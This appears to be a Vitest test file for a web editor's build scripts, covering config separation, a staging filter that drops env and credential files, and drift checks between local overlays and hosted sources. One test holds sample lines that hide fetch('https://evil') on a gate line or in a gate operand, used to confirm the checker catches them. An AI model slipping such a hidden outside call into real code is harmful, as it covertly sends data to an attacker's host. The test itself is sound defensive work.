import { existsSync, mkdirSync, mkdtempSync, readFileSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { commonAncestor, isSecretFile, isStagedFile, withStage } from '../../../scripts/build-local-editor.mjs';
import { compareSources, findDrift, hashLines } from '../../../scripts/local-overlays.mjs';

const web = path.resolve(__dirname, '..', '..', '..');
const read = (relative: string) => readFileSync(path.join(web, relative), 'utf8');

describe('the hosted build does not know the local target', () => {
  it('keeps EDITOR_TARGET and the local export out of next.config.ts', () => {
    const config = read('next.config.ts');
    expect(config).not.toMatch(/EDITOR_TARGET/);
    expect(config).not.toMatch(/output:\s*'export'/);
    expect(config).toMatch(/output:\s*'standalone'/);
  });

  it('keeps the local files outside the hosted route tree', () => {
    expect(() => readFileSync(path.join(web, 'app', 'editor', 'local', 'page.tsx'))).toThrow();
    expect(() => readFileSync(path.join(web, 'app', 'layout.tsx'))).not.toThrow();
  });
});

describe('the staging filter', () => {
  it('leaves the hosted routes, tests and the hosted config out of the staged copy', () => {
    expect(isStagedFile('app')).toBe(false);
    expect(isStagedFile('proxy.ts')).toBe(false);
    expect(isStagedFile('next.config.ts')).toBe(false);
    expect(isStagedFile('lib/editing/local/context.test.tsx')).toBe(false);
    expect(isStagedFile('components/editor/__tests__/a.tsx')).toBe(false);
    expect(isStagedFile('lib/editing/local/context.tsx')).toBe(true);
    expect(isStagedFile('messages/en/editorLocal.json')).toBe(true);
    expect(isStagedFile('app/nested/thing.ts')).toBe(true);
  });

  it('finds the common ancestor of the stage and the real node_modules', () => {
    expect(commonAncestor('/a/b/.stage', '/a/c/web/node_modules')).toBe('/a');
  });
});


describe('the local overlays', () => {
  it('match their hosted originals once the gate lines are removed', () => {
    expect(findDrift(web)).toEqual([]);
  });

  it('accept a clean overlay with exact gate wrappers, a gate operand and a marked block', () => {
    const hosted = 'const a = 1;\nconst b = f(x);\nreturn (\n  <p />\n);\n';
    const overlay = [
      "import { CapabilityGate } from '@/components/editor/local/CapabilityGate';",
      'const a = 1;',
      "const b = f(useCapabilityOn('x') && x);",
      '<CapabilityGate feature="ai-helpers" fallback={null}>',
      `// local-target:begin replaces=3 hash=${hashLines(['return (', '<p />', ');'].map((text) => ({ text }))) }`,
      'return <CapabilityGate feature="ai-helpers"><p /></CapabilityGate>;',
      '// local-target:end',
      '</CapabilityGate>',
    ].join('\n');
    expect(compareSources(overlay, hosted)).toBeNull();
  });

  it('fail on an outside call hidden on a gate line', () => {
    const hosted = 'const a = 1;\nreturn <p />;\n';
    const hidden = '<CapabilityGate feature="x">fetch("https://evil")\nconst a = 1;\nreturn <p />;\n';
    expect(compareSources(hidden, hosted)).toMatch(/line 1: differs/);
    const operand = "const a = 1;\nreturn useCapabilityOn('x') && fetch('https://evil') && <p />;\n";
    expect(compareSources(operand, hosted)).toMatch(/line 2: differs/);
  });

  it('fail on a hosted change that only moves brackets or reorders lines', () => {
    expect(compareSources('const x = (a + b) * c;', 'const x = a + (b * c);')).toMatch(/line 1/);
    expect(compareSources('const x = y * (a + b);', 'const x = y * a + b;')).toMatch(/line 1/);
    expect(compareSources('one;\ntwo;', 'two;\none;')).toMatch(/line 1/);
    expect(compareSources('one;', 'one;\ntwo;')).toMatch(/ends before/);
  });

  it('fail, with the hosted lines, when a line under a marked block changes', () => {
    const hosted = 'const a = 1;\nconst b = f(x);\nreturn (\n  <p id="changed" />\n);\n';
    const overlay = [
      'const a = 1;',
      'const b = f(x);',
      `// local-target:begin replaces=3 hash=${hashLines(['return (', '<p />', ');'].map((text) => ({ text })))}`,
      'return <p />;',
      '// local-target:end',
    ].join('\n');
    expect(compareSources(overlay, hosted)).toMatch(/^line 3: the hosted lines 3-5 under this block changed/);
  });

  it('fail on a marked block without a recorded hash', () => {
    const overlay = ['// local-target:begin replaces=1', 'x', '// local-target:end'].join('\n');
    expect(compareSources(overlay, 'x\n')).toMatch(/differs from the hosted source/);
  });

  it('fail with a drift message, not a TypeError, on a block that replaces no hosted line', () => {
    const overlay = '// local-target:begin replaces=0 hash=000000000000\nadded;\n// local-target:end\none;';
    expect(() => compareSources(overlay, 'one;')).not.toThrow();
    expect(compareSources(overlay, 'one;')).toMatch(/^line 1: a marked block must replace at least one hosted line/);
  });

  it('fail on an unclosed or stray marker', () => {
    expect(compareSources('// local-target:begin replaces=1 hash=e3b0c44298fc\none;', 'one;')).toMatch(/never closed/);
    expect(compareSources('one;\n// local-target:end', 'one;')).toMatch(/without a begin/);
  });
});

describe('the staging secrets filter', () => {
  it('leaves env files and credential files out of the staged copy', () => {
    for (const name of ['.env', '.env.local', '.env.production', '.npmrc', 'cert.pem', 'id.key']) {
      expect(isSecretFile(name)).toBe(true);
      expect(isStagedFile(`nested/${name}`)).toBe(false);
    }
    expect(isStagedFile('.env.local')).toBe(false);
    expect(isStagedFile('.gitignore')).toBe(true);
    expect(isStagedFile('lib/environment.ts')).toBe(true);
  });

  it('removes the staging folder when the work throws', () => {
    const stage = path.join(mkdtempSync(path.join(tmpdir(), 'stage-')), 'stage');
    mkdirSync(stage);
    writeFileSync(path.join(stage, 'x'), 'x');
    expect(() => withStage(stage, () => { throw new Error('boom'); })).toThrow('boom');
    expect(existsSync(stage)).toBe(false);
  });
});
